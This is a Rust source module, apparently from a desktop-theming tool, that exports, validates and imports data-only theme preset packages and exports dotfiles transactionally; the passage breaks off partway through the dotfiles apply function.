//! Preset packages, allowlist validation, gallery and dotfiles
//! export (Milestone Q).
//!
//! A preset is a rice shared as data, never as code. The package
//! reuses the deterministic `.tar.gz` package format from Milestone
//! F/K (checksums, optional HMAC signature, sanitization from I2)
//! and carries exactly five payload files:
//!
//! - `project.sudp.json` — SUDP manifest (type `rice`)
//! - `preset/preset.json` — preset metadata (author, version,
//!   license, dependencies, isDark, dominant color)
//! - `rice/rice.json` — the rice model (N/O/P layers)
//! - `theme/tokens.json` — theme tokens, the one source of truth
//! - `README.md` — generated install notes
//!
//! The allowlist validator is the security core: only those paths,
//! only known metadata keys, no command/script/exec keys anywhere,
//! no secrets, no URLs, no absolute paths, a license audit, and
//! trust levels that never overclaim. Importing a preset only
//! produces a draft; installing goes through the existing package
//! plan/apply. Nothing in a preset is ever executed.
//!
//! Dotfiles export renders a local directory (generated files are
//! supplied by the caller, so adapters stay outside the core),
//! shows a per-file diff, writes differing files as `.new` unless
//! overwrite is approved, and applies through the transactional
//! apply from G. `git init` runs only on explicit request and
//! never commits or pushes.

use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;

use serde::{Deserialize, Serialize};

use crate::catalog::{
    assess_trust, dominant_color, hue_family, is_dark_tokens, CatalogSourceKind, TrustLevel,
};
use crate::package::{
    build_archive, inspect_package, package_payload, sanitize_payload, sha256_hex,
    PackageFileEntry, PackageInspect, PackageManifest, PackageTarget, SDK_COMPATIBILITY,
};
use crate::package_trust::{sign_manifest, signing_key_from_env, DEFAULT_SIGNING_KEY_ENV};
use crate::project::{Author, Content, ProjectManifest, ProjectMeta, ProjectType, TargetRef};
use crate::rice::{canonical_rice_json, RiceProject};
use crate::sanitize::{is_command_key, sanitize_text, sanitize_value, SanitizationReport};
use crate::storage::{atomic_write_bytes, resolve_inside, ProjectError, MANIFEST_FILE};
use crate::theme::ThemeTokens;
use crate::transaction::{Transaction, TransactionEntry};
use crate::validate::{is_reverse_id, is_safe_relative_path, is_semver, ValidationError};

pub const PRESET_FORMAT: &str = "scarlix.preset";
pub const PRESET_FORMAT_VERSION: &str = "1.0.0";
pub const PRESET_META_FILE: &str = "preset/preset.json";
pub const PRESET_RICE_FILE: &str = "rice/rice.json";
pub const PRESET_TOKENS_FILE: &str = "theme/tokens.json";
pub const PRESET_README_FILE: &str = "README.md";

/// The complete payload allowlist. Anything else is refused.
pub const PRESET_ALLOWED_FILES: &[&str] = &[
    MANIFEST_FILE,
    PRESET_META_FILE,
    PRESET_RICE_FILE,
    PRESET_TOKENS_FILE,
    PRESET_README_FILE,
];

const PRESET_META_KEYS: &[&str] = &[
    "format",
    "formatVersion",
    "id",
    "name",
    "version",
    "author",
    "license",
    "description",
    "dependencies",
    "isDark",
    "dominantColor",
];

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PresetMeta {
    pub format: String,
    pub format_version: String,
    pub id: String,
    pub name: String,
    pub version: String,
    pub author: String,
    pub license: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub description: Option<String>,
    /// Adapter ids the preset needs (declared dependencies).
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub dependencies: Vec<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub is_dark: Option<bool>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub dominant_color: Option<String>,
}

impl PresetMeta {
    pub fn validate(&self) -> Vec<ValidationError> {
        let mut errors = Vec::new();
        let mut err = |path: &str, message: String| {
            errors.push(ValidationError::new(path, message));
        };
        if self.format != PRESET_FORMAT {
            err("format", format!("must be {PRESET_FORMAT:?}"));
        }
        if self.format_version != PRESET_FORMAT_VERSION {
            err(
                "formatVersion",
                format!(
                    "unsupported preset format version {:?} (expected {PRESET_FORMAT_VERSION})",
                    self.format_version
                ),
            );
        }
        if !is_reverse_id(&self.id) {
            err("id", format!("invalid reverse-domain id {:?}", self.id));
        }
        if self.name.trim().is_empty() {
            err("name", "required".into());
        }
        if !is_semver(&self.version) {
            err("version", format!("invalid semver {:?}", self.version));
        }
        if self.author.trim().is_empty() {
            err("author", "required".into());
        }
        if self.license.trim().is_empty() {
            err(
                "license",
                "required; a preset without a license must not be shared".into(),
            );
        }
        for (i, dep) in self.dependencies.iter().enumerate() {
            if !is_reverse_id(dep) {
                err(
                    &format!("dependencies[{i}]"),
                    format!("invalid adapter id {dep:?}"),
                );
            }
        }
        if let Some(color) = &self.dominant_color {
            let ok = color.len() == 7
                && color.starts_with('#')
                && color[1..].chars().all(|c| c.is_ascii_hexdigit());
            if !ok {
                err("dominantColor", format!("must be #RRGGBB, got {color:?}"));
            }
        }
        errors
    }
}

#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PresetFinding {
    /// `fail` blocks import/install, `warn` is shown, `info` notes.
    pub severity: String,
    pub path: String,
    pub message: String,
}

#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PresetValidation {
    pub valid: bool,
    pub meta: Option<PresetMeta>,
    pub trust: TrustLevel,
    pub license_audit: String,
    pub findings: Vec<PresetFinding>,
}

#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PresetExportReport {
    pub archive_path: String,
    pub archive_sha256: String,
    pub archive_size: u64,
    pub meta: PresetMeta,
    pub sanitization: SanitizationReport,
    pub validation: PresetValidation,
}

#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PresetImport {
    pub meta: PresetMeta,
    pub rice: RiceProject,
    pub tokens: ThemeTokens,
    pub validation: PresetValidation,
}

fn finding(severity: &str, path: &str, message: impl Into<String>) -> PresetFinding {
    PresetFinding {
        severity: severity.into(),
        path: path.into(),
        message: message.into(),
    }
}

/// License audit: known permissive/copyleft identifiers are named,
/// anything else is a warning, never a guess about the terms.
pub fn audit_license(license: &str) -> (String, Option<PresetFinding>) {
    let normalized = license.trim();
    const PERMISSIVE: &[&str] = &[
        "MIT",
        "Apache-2.0",
        "BSD-2-Clause",
        "BSD-3-Clause",
        "CC0-1.0",
        "Unlicense",
        "0BSD",
        "ISC",
    ];
    const COPYLEFT: &[&str] = &[
        "GPL-2.0-only",
        "GPL-2.0-or-later",
        "GPL-3.0-only",
        "GPL-3.0-or-later",
        "AGPL-3.0-only",
        "AGPL-3.0-or-later",
        "LGPL-2.1-or-later",
        "LGPL-3.0-or-later",
        "MPL-2.0",
        "CC-BY-SA-4.0",
    ];
    if normalized.is_empty() {
        return (
            "missing".into(),
            Some(finding(
                "fail",
                "license",
                "no license declared; do not redistribute this preset",
            )),
        );
    }
    if PERMISSIVE.contains(&normalized) {
        return (format!("permissive ({normalized})"), None);
    }
    if COPYLEFT.contains(&normalized) {
        return (
            format!("copyleft ({normalized})"),
            Some(finding(
                "warn",
                "license",
                format!(
                    "{normalized} is copyleft: sharing derivatives carries its obligations; Studio only reads the data"
                ),
            )),
        );
    }
    (
        format!("unknown ({normalized})"),
        Some(finding(
            "warn",
            "license",
            format!(
                "license {normalized:?} is not a recognized SPDX identifier; terms are unverified"
            ),
        )),
    )
}

fn scan_json_value(value: &serde_json::Value, path: &str, findings: &mut Vec<PresetFinding>) {
    match value {
        serde_json::Value::Object(map) => {
            for (key, child) in map {
                let child_path = format!("{path}.{key}");
                if is_command_key(key) {
                    findings.push(finding(
                        "fail",
                        &child_path,
                        "command/script keys are not allowed in a preset",
                    ));
                }
                scan_json_value(child, &child_path, findings);
            }
        }
        serde_json::Value::Array(items) => {
            for (i, item) in items.iter().enumerate() {
                scan_json_value(item, &format!("{path}[{i}]"), findings);
            }
        }
        serde_json::Value::String(text) => {
            if text.contains("://") {
                findings.push(finding(
                    "fail",
                    path,
                    "URLs are not allowed in a preset (no downloads, no tracking)",
                ));
            }
            if text.starts_with('/') || text.starts_with("~/") || text.contains(":\\") {
                findings.push(finding(
                    "fail",
                    path,
                    "absolute/personal paths are not allowed in a preset",
                ));
            }
        }
        _ => {}
    }
}

/// Allowlist validation over a preset payload (path → bytes) plus
/// its package manifest. Pure and offline; executes nothing.
pub fn validate_preset_payload(
    payload: &BTreeMap<String, Vec<u8>>,
    manifest: Option<&PackageManifest>,
) -> PresetValidation {
    let mut findings = Vec::new();

    for path in payload.keys() {
        if !PRESET_ALLOWED_FILES.contains(&path.as_str()) {
            findings.push(finding(
                "fail",
                path,
                "file is not on the preset allowlist (only preset/rice/theme data and README)",
            ));
        }
        if !is_safe_relative_path(path) {
            findings.push(finding("fail", path, "unsafe payload path"));
        }
    }
    for required in PRESET_ALLOWED_FILES {
        if !payload.contains_key(*required) {
            findings.push(finding("fail", required, "required preset file is missing"));
        }
    }

    // Metadata: known keys only, then semantic validation.
    let mut meta: Option<PresetMeta> = None;
    if let Some(bytes) = payload.get(PRESET_META_FILE) {
        match std::str::from_utf8(bytes)
            .ok()
            .and_then(|t| serde_json::from_str::<serde_json::Value>(t).ok())
        {
            Some(value) => {
                if let Some(object) = value.as_object() {
                    for key in object.keys() {
                        if !PRESET_META_KEYS.contains(&key.as_str()) {
                            findings.push(finding(
                                "fail",
                                &format!("{PRESET_META_FILE}.{key}"),
                                "unknown preset metadata key (allowlist)",
                            ));
                        }
                    }
                } else {
                    findings.push(finding(
                        "fail",
                        PRESET_META_FILE,
                        "metadata must be a JSON object",
                    ));
                }
                scan_json_value(&value, PRESET_META_FILE, &mut findings);
                match serde_json::from_value::<PresetMeta>(value) {
                    Ok(parsed) => {
                        for issue in parsed.validate() {
                            findings.push(finding(
                                "fail",
                                &format!("{PRESET_META_FILE}.{}", issue.path),
                                issue.message,
                            ));
                        }
                        meta = Some(parsed);
                    }
                    Err(e) => findings.push(finding(
                        "fail",
                        PRESET_META_FILE,
                        format!("metadata does not parse: {e}"),
                    )),
                }
            }
            None => findings.push(finding(
                "fail",
                PRESET_META_FILE,
                "metadata is not valid JSON",
            )),
        }
    }

    // Rice model: parse + semantic validation + raw scan.
    if let Some(bytes) = payload.get(PRESET_RICE_FILE) {
        match std::str::from_utf8(bytes) {
            Ok(text) => {
                if let Ok(value) = serde_json::from_str::<serde_json::Value>(text) {
                    scan_json_value(&value, PRESET_RICE_FILE, &mut findings);
                    let (_, redactions) = sanitize_value(&value, PRESET_RICE_FILE);
                    for redaction in redactions {
                        findings.push(finding(
                            "fail",
                            &redaction.path,
                            "secret/command/machine data must not be in a preset",
                        ));
                    }
                }
                match RiceProject::from_json(text) {
                    Ok(rice) => {
                        for issue in rice.validate() {
                            findings.push(finding(
                                "fail",
                                &format!("{PRESET_RICE_FILE}.{}", issue.path),
                                issue.message,
                            ));
                        }
                    }
                    Err(e) => findings.push(finding("fail", PRESET_RICE_FILE, e.message)),
                }
            }
            Err(_) => findings.push(finding("fail", PRESET_RICE_FILE, "rice file is not UTF-8")),
        }
    }

    // Theme tokens.
    if let Some(bytes) = payload.get(PRESET_TOKENS_FILE) {
        match std::str::from_utf8(bytes) {
            Ok(text) => {
                if let Ok(value) = serde_json::from_str::<serde_json::Value>(text) {
                    scan_json_value(&value, PRESET_TOKENS_FILE, &mut findings);
                }
                match ThemeTokens::from_json(text) {
                    Ok(tokens) => {
                        for issue in tokens.validate() {
                            findings.push(finding(
                                "fail",
                                &format!("{PRESET_TOKENS_FILE}.{}", issue.path),
                                issue.message,
                            ));
                        }
                    }
                    Err(e) => findings.push(finding("fail", PRESET_TOKENS_FILE, e.message)),
                }
            }
            Err(_) => findings.push(finding(
                "fail",
                PRESET_TOKENS_FILE,
                "tokens file is not UTF-8",
            )),
        }
    }

    // SUDP manifest must agree with the preset metadata.
    if let Some(bytes) = payload.get(MANIFEST_FILE) {
        match std::str::from_utf8(bytes) {
            Ok(text) => match ProjectManifest::from_json(text) {
                Ok(project) => {
                    for issue in project.validate() {
                        findings.push(finding(
                            "fail",
                            &format!("{MANIFEST_FILE}.{}", issue.path),
                            issue.message,
                        ));
                    }
                    if project.project.project_type != ProjectType::Rice {
                        findings.push(finding(
                            "fail",
                            MANIFEST_FILE,
                            "preset project type must be \"rice\"",
                        ));
                    }
                    if let Some(meta) = &meta {
                        if project.project.id != meta.id
                            || project.project.version != meta.version
                            || project.project.license.as_deref() != Some(meta.license.as_str())
                        {
                            findings.push(finding(
                                "fail",
                                MANIFEST_FILE,
                                "project manifest and preset metadata disagree (id/version/license)",
                            ));
                        }
                    }
                }
                Err(e) => findings.push(finding("fail", MANIFEST_FILE, e.message)),
            },
            Err(_) => findings.push(finding("fail", MANIFEST_FILE, "manifest is not UTF-8")),
        }
    }

    // README is text only and gets the string-level secret scan.
    if let Some(bytes) = payload.get(PRESET_README_FILE) {
        match std::str::from_utf8(bytes) {
            Ok(text) => {
                let (_, redactions) = sanitize_text(text, PRESET_README_FILE);
                for redaction in redactions {
                    findings.push(finding(
                        "fail",
                        &redaction.path,
                        "README contains secret/personal data",
                    ));
                }
            }
            Err(_) => findings.push(finding(
                "fail",
                PRESET_README_FILE,
                "README is not UTF-8 text",
            )),
        }
    }

    // Package manifest agreement + permissions must be empty: a
    // preset is appearance data and needs no permissions.
    if let Some(manifest) = manifest {
        if !manifest.permissions.is_empty() {
            findings.push(finding(
                "fail",
                "permissions",
                "presets must not declare permissions (appearance data only)",
            ));
        }
        if let Some(meta) = &meta {
            if manifest.id != meta.id || manifest.version != meta.version {
                findings.push(finding(
                    "fail",
                    "scarlix-package.json",
                    "package manifest and preset metadata disagree (id/version)",
                ));
            }
        }
    }

    let (license_audit, license_finding) = match &meta {
        Some(meta) => audit_license(&meta.license),
        None => ("unknown".into(), None),
    };
    if let Some(f) = license_finding {
        findings.push(f);
    }

    let (trust, trust_warnings) = assess_trust(
        CatalogSourceKind::LocalPackage,
        meta.as_ref().map(|m| m.author.as_str()),
        meta.as_ref().map(|m| m.license.as_str()),
    );
    for warning in trust_warnings {
        findings.push(finding("warn", "trust", warning));
    }

    let valid = !findings.iter().any(|f| f.severity == "fail");
    PresetValidation {
        valid,
        meta,
        trust,
        license_audit,
        findings,
    }
}

fn preset_readme(meta: &PresetMeta) -> String {
    format!(
        "# {} {}\n\nRice preset by {} (license: {}).\n\n{}\n\n## Install\n\nOpen this preset in ScarLiX Studio: the gallery can Try it as a \
draft (nothing on your desktop changes) or Install it into a local \
library. Applying a rice writes only Studio-owned files through a \
transactional apply with backup and undo; your own shell/compositor \
config is never edited — at most one include line is added by you, \
following the instructions Studio shows.\n\nDependencies (adapters): {}\n",
        meta.name,
        meta.version,
        meta.author,
        meta.license,
        meta.description.as_deref().unwrap_or(""),
        if meta.dependencies.is_empty() {
            "none declared".to_string()
        } else {
            meta.dependencies.join(", ")
        }
    )
}

fn preset_payload(
    meta: &PresetMeta,
    rice: &RiceProject,
    tokens: &ThemeTokens,
) -> Result<BTreeMap<String, Vec<u8>>, ProjectError> {
    let project = ProjectManifest {
        schema: None,
        format: "SUDP".into(),
        format_version: "1.0.0".into(),
        project: ProjectMeta {
            id: meta.id.clone(),
            name: meta.name.clone(),
            description: meta.description.clone(),
            version: meta.version.clone(),
            project_type: ProjectType::Rice,
            license: Some(meta.license.clone()),
            authors: vec![Author {
                name: meta.author.clone(),
                url: None,
            }],
        },
        targets: meta
            .dependencies
            .iter()
            .map(|dep| TargetRef {
                adapter_id: dep.clone(),
                version_constraint: None,
                required: true,
            })
            .collect(),
        content: Content {
            theme: Some(PRESET_TOKENS_FILE.into()),
            rice: Some(PRESET_RICE_FILE.into()),
            widgets: Vec::new(),
            plugins: Vec::new(),
        },
        assets: Vec::new(),
        extensions: BTreeMap::new(),
        extra: BTreeMap::new(),
    };
    let mut payload = BTreeMap::new();
    let mut insert = |path: &str, text: String| {
        payload.insert(path.to_string(), text.into_bytes());
    };
    let mut project_json = serde_json::to_string_pretty(&project)
        .map_err(|e| ProjectError::new("PRESET_INVALID", format!("project manifest: {e}")))?;
    project_json.push('\n');
    insert(MANIFEST_FILE, project_json);
    let mut meta_json = serde_json::to_string_pretty(meta)
        .map_err(|e| ProjectError::new("PRESET_INVALID", format!("preset metadata: {e}")))?;
    meta_json.push('\n');
    insert(PRESET_META_FILE, meta_json);
    insert(PRESET_RICE_FILE, canonical_rice_json(rice));
    let mut tokens_json = serde_json::to_string_pretty(tokens)
        .map_err(|e| ProjectError::new("PRESET_INVALID", format!("theme tokens: {e}")))?;
    tokens_json.push('\n');
    insert(PRESET_TOKENS_FILE, tokens_json);
    insert(PRESET_README_FILE, preset_readme(meta));
    Ok(payload)
}

/// Export the current rice draft as a deterministic preset package.
/// Metadata is completed with computed isDark/dominantColor, the
/// payload is sanitized (I2) and must pass the allowlist validator
/// before anything is written.
pub fn export_preset_package(
    mut meta: PresetMeta,
    rice: &RiceProject,
    tokens: &ThemeTokens,
    dest_file: &Path,
    approve_overwrite: bool,
    sign_as: Option<&str>,
) -> Result<PresetExportReport, ProjectError> {
    meta.format = PRESET_FORMAT.into();
    meta.format_version = PRESET_FORMAT_VERSION.into();
    meta.is_dark = is_dark_tokens(tokens);
    meta.dominant_color = dominant_color(tokens);
    let issues = meta.validate();
    if !issues.is_empty() {
        return Err(ProjectError {
            code: "PRESET_INVALID",
            message: "preset metadata failed validation".into(),
            issues,
        });
    }
    let rice_issues = rice.validate();
    if !rice_issues.is_empty() {
        return Err(ProjectError {
            code: "PRESET_INVALID",
            message: "rice draft failed validation".into(),
            issues: rice_issues,
        });
    }
    if dest_file.exists() && !approve_overwrite {
        return Err(ProjectError::new(
            "PRESET_EXPORT_EXISTS",
            format!(
                "{} already exists; explicit approval is required to replace it",
                dest_file.display()
            ),
        ));
    }
    let payload = preset_payload(&meta, rice, tokens)?;
    let (payload, redactions) = sanitize_payload(payload);
    let validation = validate_preset_payload(&payload, None);
    if !validation.valid {
        let fails: Vec<String> = validation
            .findings
            .iter()
            .filter(|f| f.severity == "fail")
            .map(|f| format!("{}: {}", f.path, f.message))
            .collect();
        return Err(ProjectError::new(
            "PRESET_VALIDATION_FAILED",
            format!(
                "preset does not pass the allowlist validator: {}",
                fails.join("; ")
            ),
        ));
    }
    let files: Vec<PackageFileEntry> = payload
        .iter()
        .map(|(path, bytes)| PackageFileEntry {
            path: path.clone(),
            sha256: sha256_hex(bytes),
            size: bytes.len() as u64,
        })
        .collect();
    let mut manifest = PackageManifest {
        manifest_version: crate::package::PACKAGE_MANIFEST_VERSION.into(),
        format: crate::package::PACKAGE_FORMAT.into(),
        id: meta.id.clone(),
        name: meta.name.clone(),
        version: meta.version.clone(),
        description: meta.description.clone(),
        license: meta.license.clone(),
        author: meta.author.clone(),
        publisher: Some(meta.author.clone()),
        sudp_compatibility: "1.0.0".into(),
        sdk_compatibility: SDK_COMPATIBILITY.into(),
        targets: meta
            .dependencies
            .iter()
            .map(|dep| PackageTarget {
                adapter_id: dep.clone(),
                version_constraint: None,
            })
            .collect(),
        permissions: Vec::new(),
        files,
        lockfile: None,
        signature: None,
        extra: Default::default(),
    };
    if let Some(signer) = sign_as {
        let key = signing_key_from_env(DEFAULT_SIGNING_KEY_ENV)?;
        sign_manifest(&mut manifest, signer, &key)?;
    }
    let archive = build_archive(&manifest, &payload)?;
    if let Some(parent) = dest_file.parent() {
        if !parent.as_os_str().is_empty() {
            fs::create_dir_all(parent).map_err(|e| {
                ProjectError::new("IO_ERROR", format!("creating {}: {e}", parent.display()))
            })?;
        }
    }
    atomic_write_bytes(dest_file, &archive)?;
    Ok(PresetExportReport {
        archive_path: dest_file.display().to_string(),
        archive_sha256: sha256_hex(&archive),
        archive_size: archive.len() as u64,
        meta,
        sanitization: SanitizationReport::new(redactions),
        validation,
    })
}

/// Validate a preset package file (checksums via package inspect,
/// then the allowlist validator). Extracts and executes nothing.
pub fn validate_preset_package(path: &Path) -> Result<PresetValidation, ProjectError> {
    let inspect: PackageInspect = inspect_package(path)?;
    let payload = package_payload(path)?;
    let mut validation = validate_preset_payload(&payload, Some(&inspect.manifest));
    if inspect.signature_status.status == "failed" {
        validation.findings.push(finding(
            "fail",
            "signature",
            inspect.signature_status.detail.clone(),
        ));
        validation.valid = false;
    } else if inspect.signature_status.status != "unsigned" {
        validation.findings.push(finding(
            "info",
            "signature",
            inspect.signature_status.detail.clone(),
        ));
    }
    Ok(validation)
}

/// Import a preset as a draft (Try). Refuses invalid presets;
/// writes nothing anywhere.
pub fn import_preset_package(path: &Path) -> Result<PresetImport, ProjectError> {
    let validation = validate_preset_package(path)?;
    if !validation.valid {
        let fails: Vec<String> = validation
            .findings
            .iter()
            .filter(|f| f.severity == "fail")
            .map(|f| format!("{}: {}", f.path, f.message))
            .collect();
        return Err(ProjectError::new(
            "PRESET_VALIDATION_FAILED",
            format!(
                "preset refused by the allowlist validator: {}",
                fails.join("; ")
            ),
        ));
    }
    let payload = package_payload(path)?;
    let meta = validation
        .meta
        .clone()
        .ok_or_else(|| ProjectError::new("PRESET_INVALID", "preset metadata missing"))?;
    let rice_text = std::str::from_utf8(&payload[PRESET_RICE_FILE])
        .map_err(|_| ProjectError::new("PRESET_INVALID", "rice file is not UTF-8"))?;
    let rice = RiceProject::from_json(rice_text).map_err(|e| ProjectError {
        code: "PRESET_INVALID",
        message: e.message.clone(),
        issues: vec![e],
    })?;
    let tokens_text = std::str::from_utf8(&payload[PRESET_TOKENS_FILE])
        .map_err(|_| ProjectError::new("PRESET_INVALID", "tokens file is not UTF-8"))?;
    let tokens = ThemeTokens::from_json(tokens_text).map_err(|e| ProjectError {
        code: "PRESET_INVALID",
        message: e.message.clone(),
        issues: vec![e],
    })?;
    Ok(PresetImport {
        meta,
        rice,
        tokens,
        validation,
    })
}

#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PresetCard {
    pub meta: PresetMeta,
    pub palette: Vec<String>,
    pub hue_family: Option<String>,
    pub bar_position: String,
    pub bar_form: String,
    pub widget_count: usize,
    pub keybind_count: usize,
    pub source_path: String,
    pub trust: TrustLevel,
    pub license_audit: String,
    pub valid: bool,
    pub findings: Vec<PresetFinding>,
}

#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PresetGalleryScan {
    pub cards: Vec<PresetCard>,
    pub warnings: Vec<String>,
}

fn card_from_package(path: &Path) -> Result<PresetCard, ProjectError> {
    let validation = validate_preset_package(path)?;
    let meta = validation
        .meta
        .clone()
        .ok_or_else(|| ProjectError::new("PRESET_INVALID", "preset metadata missing"))?;
    let payload = package_payload(path)?;
    let tokens = payload
        .get(PRESET_TOKENS_FILE)
        .and_then(|b| std::str::from_utf8(b).ok())
        .and_then(|t| ThemeTokens::from_json(t).ok());
    let palette = tokens
        .as_ref()
        .map(|t| {
            [
                "background",
                "surface",
                "surfaceElevated",
                "primary",
                "secondary",
                "accent",
                "text",
            ]
            .iter()
            .filter_map(|name| t.colors.get(*name).cloned())
            .collect()
        })
        .unwrap_or_default();
    let rice = payload
        .get(PRESET_RICE_FILE)
        .and_then(|b| std::str::from_utf8(b).ok())
        .and_then(|t| RiceProject::from_json(t).ok());
    Ok(PresetCard {
        hue_family: meta
            .dominant_color
            .as_deref()
            .and_then(hue_family)
            .map(str::to_string),
        bar_position: rice
            .as_ref()
            .map(|r| format!("{:?}", r.shell.bar.position).to_ascii_lowercase())
            .unwrap_or_else(|| "unknown".into()),
        bar_form: rice
            .as_ref()
            .map(|r| format!("{:?}", r.shell.bar.form).to_ascii_lowercase())
            .unwrap_or_else(|| "unknown".into()),
        widget_count: rice
            .as_ref()
            .map(|r| r.shell.desktop_widgets.len() + r.shell.lock_widgets.len())
            .unwrap_or(0),
        keybind_count: rice
            .as_ref()
            .map(|r| r.compositor.keybinds.len())
            .unwrap_or(0),
        source_path: path.display().to_string(),
        trust: validation.trust,
        license_audit: validation.license_audit.clone(),
        valid: validation.valid,
        findings: validation.findings.clone(),
        palette,
        meta,
    })
}

/// Scan local sources for preset packages (gallery). Strictly
/// local: package files or a directory containing them (one level).
/// Invalid presets still get a card with findings, so the user sees
/// why they cannot be tried/installed.
pub fn scan_preset_gallery(sources: &[PathBuf]) -> PresetGalleryScan {
    let mut cards = Vec::new();
    let mut warnings = Vec::new();
    let consider = |path: &Path, cards: &mut Vec<PresetCard>, warnings: &mut Vec<String>| {
        if path.is_file()
            && path
                .file_name()
                .is_some_and(|n| n.to_string_lossy().ends_with(".tar.gz"))
        {
            match card_from_package(path) {
                Ok(card) => cards.push(card),
                Err(e) => warnings.push(format!("{}: {e}", path.display())),
            }
        }
    };
    for source in sources {
        if source.is_dir() {
            match fs::read_dir(source) {
                Ok(read) => {
                    let mut children: Vec<PathBuf> =
                        read.filter_map(|e| e.ok().map(|e| e.path())).collect();
                    children.sort();
                    for child in children {
                        consider(&child, &mut cards, &mut warnings);
                    }
                }
                Err(e) => warnings.push(format!("{}: {e}", source.display())),
            }
        } else {
            consider(source, &mut cards, &mut warnings);
        }
    }
    cards.sort_by(|a, b| {
        a.meta
            .name
            .cmp(&b.meta.name)
            .then(a.meta.id.cmp(&b.meta.id))
    });
    PresetGalleryScan { cards, warnings }
}

// --- Dotfiles export -------------------------------------------------

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct DotfileFile {
    pub path: String,
    pub content: String,
}

#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct DotfilePlanEntry {
    pub path: String,
    /// `create`, `unchanged`, `replace` (approved) or `conflict-new`
    /// (differs and overwrite not approved: written as `<path>.new`).
    pub action: String,
    pub size: u64,
    pub sha256: String,
    pub existing_sha256: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct DotfilesPlan {
    pub dest_dir: String,
    pub entries: Vec<DotfilePlanEntry>,
    pub warnings: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct DotfilesReport {
    pub dest_dir: String,
    pub written: Vec<String>,
    pub unchanged: Vec<String>,
    pub transaction_id: Option<String>,
    pub backup_dir: Option<String>,
    pub git_initialized: bool,
    pub warnings: Vec<String>,
}

fn sanitized_dotfiles(
    files: &[DotfileFile],
) -> Result<(Vec<DotfileFile>, Vec<String>), ProjectError> {
    let mut warnings = Vec::new();
    let mut seen = BTreeSet::new();
    let mut out = Vec::new();
    for file in files {
        if !is_safe_relative_path(&file.path) || file.path.starts_with(".git/") {
            return Err(ProjectError::new(
                "DOTFILES_INVALID",
                format!("unsafe dotfiles path {:?}", file.path),
            ));
        }
        if !seen.insert(file.path.clone()) {
            return Err(ProjectError::new(
                "DOTFILES_INVALID",
                format!("duplicate dotfiles path {:?}", file.path),
            ));
        }
        let (cleaned, redactions) = sanitize_text(&file.content, &file.path);
        for redaction in redactions {
            warnings.push(format!(
                "{}: personal/secret data redacted before export",
                redaction.path
            ));
        }
        out.push(DotfileFile {
            path: file.path.clone(),
            content: cleaned,
        });
    }
    out.sort_by(|a, b| a.path.cmp(&b.path));
    Ok((out, warnings))
}

/// Plan a dotfiles export: per-file diff against the destination.
/// Writes nothing.
pub fn plan_dotfiles_export(
    files: &[DotfileFile],
    dest_dir: &Path,
    approve_overwrite: bool,
) -> Result<DotfilesPlan, ProjectError> {
    let (files, warnings) = sanitized_dotfiles(files)?;
    let mut entries = Vec::new();
    for file in &files {
        let dest = dest_dir.join(&file.path);
        let existing = if dest.is_file() {
            Some(sha256_hex(&fs::read(&dest).map_err(|e| {
                ProjectError::new("IO_ERROR", format!("reading {}: {e}", dest.display()))
            })?))
        } else {
            None
        };
        let sha = sha256_hex(file.content.as_bytes());
        let action = match &existing {
            None => "create",
            Some(hash) if *hash == sha => "unchanged",
            Some(_) if approve_overwrite => "replace",
            Some(_) => "conflict-new",
        };
        entries.push(DotfilePlanEntry {
            path: file.path.clone(),
            action: action.into(),
            size: file.content.len() as u64,
            sha256: sha,
            existing_sha256: existing,
        });
    }
    Ok(DotfilesPlan {
        dest_dir: dest_dir.display().to_string(),
        entries,
        warnings,
    })
}

/// Apply a dotfiles export through the transactional apply (G):
/// backup, atomic writes, rollback on failure, undo/doctor after.
/// Differing files become `<path>.new` unless overwrite is
/// approved. `git init` only when explicitly requested; never a
/// commit or push.
pub fn apply_dotfiles_export(
    files: &[DotfileFile],
    dest_dir: &Path,
    approve_overwrite: bool,
    git_init: bool,
) -> Result<DotfilesReport, ProjectError> {
    let plan = plan_dotfiles_export(files, dest_dir, approve_overwrite)?;
    let (files, _) = sanitized_dotfiles(files)?;
    let by_path: BTreeMap<&str, &DotfileFile> =
        files.iter().map(|f| (f.path.as_str(), f)).collect();

    let mut tx_entries: Vec<TransactionEntry> = Vec::new();
    let mut writes: Vec<(String, String)> = Vec::new(); // (target path, content)
    let mut unchanged = Vec::new();
    for entry in &plan.entries {
        let content = by_path[entry.path.as_str()].content.clone();
        match entry.action.as_str() {
            "unchanged" => unchanged.push(entry.path.clone()),
            "create" | "replace" => {
                tx_entries.push(TransactionEntry {
                    path: entry.path.clone(),
                    existed_before: entry.existing_sha256.is_some(),
                    before_hash: entry.existing_sha256.clone(),
                    after_hash: Some(entry.sha256.clone()),
                });
                writes.push((entry.path.clone(), content));
            }
            "conflict-new" => {
                let new_path = format!("{}.new", entry.path);
                let existing_new = dest_dir.join(&new_path);
                let before = if existing_new.is_file() {
                    Some(sha256_hex(&fs::read(&existing_new).map_err(|e| {
                        ProjectError::new(
                            "IO_ERROR",
                            format!("reading {}: {e}", existing_new.display()),
                        )
                    })?))
                } else {
                    None
                };
                tx_entries.push(TransactionEntry {
                    path: new_path.clone(),
                    existed_before: before.is_some(),
                    before_hash: before,
                    after_hash: Some(entry.sha256.clone()),
                });
                writes.push((new_path, content));
            }
            _ => unreachable!(),
